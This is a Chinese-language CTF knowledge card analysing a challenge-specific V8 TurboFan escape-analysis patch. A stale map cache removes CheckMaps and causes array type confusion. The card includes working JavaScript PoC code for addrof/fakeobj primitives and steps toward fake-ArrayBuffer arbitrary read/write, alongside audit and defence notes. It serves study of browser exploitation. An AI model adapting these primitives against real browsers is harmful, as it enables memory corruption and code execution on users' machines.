---
id: binary-pwn-browser-v8-escape-analysis-virtual-object-map-cache-type-confusion
title: V8 TurboFan 逃逸分析 VirtualObject map 缓存失效遗漏：CheckMaps 被误删致 FixedArray/FixedDoubleArray 类型混淆 → addrof/fakeobj → fake ArrayBuffer 任意读写
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-escape-analysis-stale-map-cache-checkmaps-elimination-type-confusion
tags:
- v8
- browser
- turbofan
- escape-analysis
- type-confusion
- checkmaps
- addrof
- fakeobj
- arraybuffer
- pointer-compression
- pwn
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V961
  verified_at: '2026-11-18T07:14:20+08:00'
  notes: 已对照原文全文核对（本篇无本地图，正文调试截图均为 gitee 外链未下载，无法读图）：patch 三处改动（VirtualObject 增 map_/SetMap、StoreField 对 kMapOffset 缓存 map、CheckMaps 新增 else if(vobject) 分支按缓存 map 命中 params.maps() 即 MarkForDeletion、default 分支仅对直接 value input SetEscaped+SetMap(nullptr)）与原文 patch 一致；官方 PoC（v=[1.1]; o=[v]; cb(o); return v[0]）及其注释『o & v 均逃逸但只有 o 的缓存被清空』与卡内『内层虚拟对象缓存未失效→CheckMaps 误删→FixedArray/FixedDoubleArray 混淆』推理一致；addrof（u32f(addr)-1）、fakeObject（i2f64(addr+1) 写入后按对象返回）、fake FixedDoubleArray→泄露 backing store/指针压缩高字节、fake ArrayBuffer+DataView read64/write64 均与原文第3节代码一致。原文最终 ROP 执行 system 失败并 ret 到 0（5.3 节），卡内在利用步骤与 skipped 中如实标注只到任意读写与 ROP 尝试，confidence medium 恰当。基线 commit 07b0b1dcde4a99294b8028d83f4ea244885cc091 为题目构建基线、非上游受影响版本区间，未设 affected_versions。未验证点：未复跑 PoC；外链图无法核对内存截图。dedup 候选 CVE-2018-17463（0.892）等同为 CheckMaps 误删但成因不同，非同链，dedup_review 成立；dup-scan 无涉及本卡 pair。frontmatter 无 sources/source_url（校验器禁止该字段，符合规范）。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-escape-analysis-virtual-object-map-cache-type-confusion/
draft: false
kb_aliases:
- escape
- escape analysis map cache
- VirtualObject::SetMap
- 逃逸分析陈旧 map 缓存
- CheckMaps 误删
- FixedArray FixedDoubleArray 类型混淆
- V8 type confusion addrof fakeobj
---

## 一句话结论

在题目给 V8 TurboFan 逃逸分析打上的补丁里，`VirtualObject` 新增的 map 缓存只在「直接输入节点逃逸」时被清空；当内层虚拟对象作为外层对象的字段被间接带出时，它保留的陈旧 map 仍会让 `CheckMaps` 被判定为冗余而删除。优化代码随后按 FixedDoubleArray 读取一个已被回调改成对象数组（FixedArray）的 elements，得到「对象指针当浮点读、浮点当对象指针写」的类型混淆，可构造 addrof/fakeobj 原语，再伪造 FixedDoubleArray 与 ArrayBuffer 结构实现任意地址读写。

## 原理

- **逃逸分析做什么**：TurboFan 的 escape analysis 用 `VirtualObject` 追踪未逃逸对象的字段，从而做标量替换并删除冗余的 `CheckMaps`。`CheckMaps` 是优化代码的安全屏障：按固定偏移访问对象字段前，先比较对象 map 是否仍属于编译期允许的集合。
- **题目补丁**：`VirtualObject` 增加 `map_` 缓存与 `SetMap/Map` 接口；`StoreField` 写 `HeapObject::kMapOffset` 时把 value 记入 `vobject->SetMap(value)`；`CheckMaps` 在取不到常规 map 字段变量时走新增的 `else if (vobject)` 分支，用缓存的 map 判断并在命中 `params.maps()` 时 `MarkForDeletion()` 删除检查；`default` 分支（未知节点，如调用外部回调）遍历所有直接 value input，`SetEscaped` 的同时把它们的 `SetMap(nullptr)` 清空。
- **缺陷所在**：`default` 分支只清理直接输入节点的缓存。`v = [1.1]; o = [v]; cb(o);` 中 `cb(o)` 让 `o` 逃逸，`o` 的缓存被清空，但 `o` 内部字段指向的虚拟对象 `v` 没有被遍历，`v` 的旧 map（PACKED_DOUBLE_ELEMENTS）缓存保留。随后 `return v[0]` 处的 `CheckMaps` 看到缓存 map 仍命中允许集合，把检查删除。
- **类型混淆为何成立**：回调 `o[0][0] = x` 在运行时通过 `o` 改了 `v` 的 elements，使其从 double 数组 transition 成对象数组（PACKED_ELEMENTS）。但优化后的 `v[0]` 读取已不含 `CheckMaps`，仍按 double 数组的存储格式直接读 8 字节：把对象 tagged pointer 当浮点数返回（addrof）。反向地，`a[0] = i2f64(addr+1)` 会被当 double 原样写入本应按 FixedArray 存放对象指针的槽位，之后正常路径把它解释为对象指针（fakeobj）。
- **原语到任意读写**：先利用 addrof 泄露目标对象地址与指针压缩的高 32 位；再在受控数组的 elements 内伪造 FixedDoubleArray 的 map 与元素布局，用 fakeObject 得到一个可越界读的假 double 数组，泄露出 ArrayBuffer 的 backing store；最后伪造 ArrayBuffer 的 map 与字段，用 `new DataView(假 ArrayBuffer)` 得到任意地址 read64/write64。
- **性质说明**：该 map 缓存逻辑并非真实 V8 漏洞，而是题目在特定 commit 上人为引入的补丁；但「优化器状态失效不完整导致安全检查被误删」与真实 JIT 类型混淆漏洞同构，利用原语与常规 V8 逃逸链一致。

## 触发条件

- 目标为带该补丁的 V8 构建（题目基线 commit `07b0b1dcde4a99294b8028d83f4ea244885cc091` 上应用 patch），d8 或 Chrome 均可。
- 代码能被 TurboFan 优化（循环预热或调试原语强制优化），并写出「外层数组包含内层 double 数组，外层传给未知回调后返回内层元素」的形状，使内层虚拟对象被间接带出。
- 回调在运行时修改内层数组的 elements kind（写入对象），而优化代码仍相信旧的 double 数组 map。
- 调试/利用需要 `--allow-natives-syntax`（`%DebugPrint` 等）；真实浏览器利用还要处理指针压缩、沙箱与堆布局。

## 利用步骤

1. 构造 `opt(cb)`：`let v=[1.1]; let o=[v]; cb(o); return v[0];`，多次调用预热触发 JIT。
2. 最后一次传入 `cb=(o)=>{o[0][0]=x;}`，让 `v` 的 elements 在运行时变成对象数组，而 `v` 的 CheckMaps 已被缓存 map 删除。
3. addrof：`x` 为对象时，`opt` 返回 `x` 的 tagged pointer 被当作 double；`u32f(返回值)-1` 得地址低 32 位。
4. fakeobj：把 `i2f64(fake_addr+1)` 作为浮点值经同一条优化路径写入，正常路径将其解释为对象指针，得到指向任意地址的伪对象。
5. 在受控数组元素中伪造 FixedDoubleArray 结构（map、elements、length），用 fakeObject 取得可越界读取的假数组，泄露 ArrayBuffer 的 backing store 与指针压缩高字节。
6. 伪造 ArrayBuffer map 与字段，构造假 ArrayBuffer 上的 DataView，封装 `read64/write64(addr)` 实现任意地址读写；原文随后尝试 ROP 链执行 system 未完全成功（ret 到 0），完整 RCE 需按目标版本调整偏移与 ROP。

## PoC

最小触发（官方 PoC 形态）：

```javascript
function opt(cb) {
    for (var i = 0; i < 200000; i++) { }   // 触发 JIT
    let v = [1.1];   // double elements
    let o = [v];     // o、v 均未逃逸，map 被缓存
    cb(o);           // o、v 逃逸；只清空了 o 的缓存 map
    return v[0];     // v 的 CheckMaps 被误删，仍按 double 读
}
let x = new Array(4);
for (var i = 0; i < 10; i++) { opt((o) => {}); }
console.log(opt((o) => { o[0][0] = x; }));  // 输出 x 的指针被当作 double
```

addrof/fakeobj 封装与转换辅助：

```javascript
var buf = new ArrayBuffer(8);
var dv = new DataView(buf);
function i2f64(v) { dv.setBigUint64(0, BigInt(v), true); return dv.getFloat64(0, true); }
function u32f(v) { dv.setFloat64(0, v, true); return dv.getUint32(0, true); }

function addressOf(obj) {
    return u32f(opt((o) => { o[0][0] = obj; })) - 1;
}

function fakeObject(addr) {
    var fval = i2f64(addr + 1);
    let f = eval(`(x,y,val)=>{
        for (var i = 0; i < 200000; i++) { }
        let a = [1.1,2.2,3.3,4.4];
        let b = [a];
        x(b);        // 让 b、a 逃逸，仅 b 的缓存 map 失效
        a[0] = val;  // 按 double 写入，正常路径却当作对象指针
        return y(b);
    }`);
    for (var i = 0; i < 10; i++) { f((o) => {}, (o) => {}, fval); }
    return f((o) => { o[0][0] = {}; }, (o) => { return o[0][0]; }, fval);
}
```

伪造 FixedDoubleArray/ArrayBuffer 的具体 map 字面量与偏移随版本与堆布局变化，需用 `%DebugPrint` 现场确认；`read64/write64` 通过把目标地址写进假 ArrayBuffer 的 backing store 字段、再用 `DataView` 访问实现。

## 变体与关联

- 缓存失效遗漏的变体：除 `default` 分支外，任何「只清理直接输入、不递归处理虚拟对象字段」的失效逻辑都可能留下陈旧状态；同类问题也会出现在 load elimination、redundancy elimination 等阶段。
- 原语变体：不伪造 ArrayBuffer 也可伪造 JSTypedArray 的 data_ptr 得到读写原语；指针压缩版本需先泄露高 32 位。
- 关联：[[binary-pwn-browser-v8-cve-2018-17463-object-create-side-effect-checkmaps-type-confusion]]（同样是 CheckMaps 被误删的类型混淆，成因是副作用注解错误）、[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]（伪数组/伪 TypedArray 的任意读写）、[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]（addrof/fakeobj 原语）、[[binary-pwn-browser-v8-reduceint32add-2plus2eq5-typer-hardening-oob]]（TurboFan 优化阶段缺陷的另一种利用）。
- 边界：这是题目补丁引入的缺陷，上游 V8 不含该代码；偏移、map 字面量与 elements kind 转换行为依赖具体版本，PoC 不能跨版本直接复用。

## 检测与防御

- 生产环境：及时更新 V8/浏览器，保持指针压缩与 V8 沙箱等缓解开启；JIT 类型混淆类漏洞的防御主要依赖补丁与沙箱，进程内没有可靠通用检测。
- 代码审计/题目分析：对优化器的「缓存/状态失效」逻辑重点检查——任何 `SetEscaped`、未知节点处理、去优化点是否递归清理了所有关联虚拟对象；关注新增的 map 缓存与 `CheckMaps` 删除分支的交互。
- 调试与验证：用 `--trace-turbo`/`-print-opt-code` 对比优化前后 `CheckMaps` 是否被删、`LoadElement` 是否按错误 representation 读取；用 `%DebugPrint` 确认 elements kind 与 map 的实际变化。
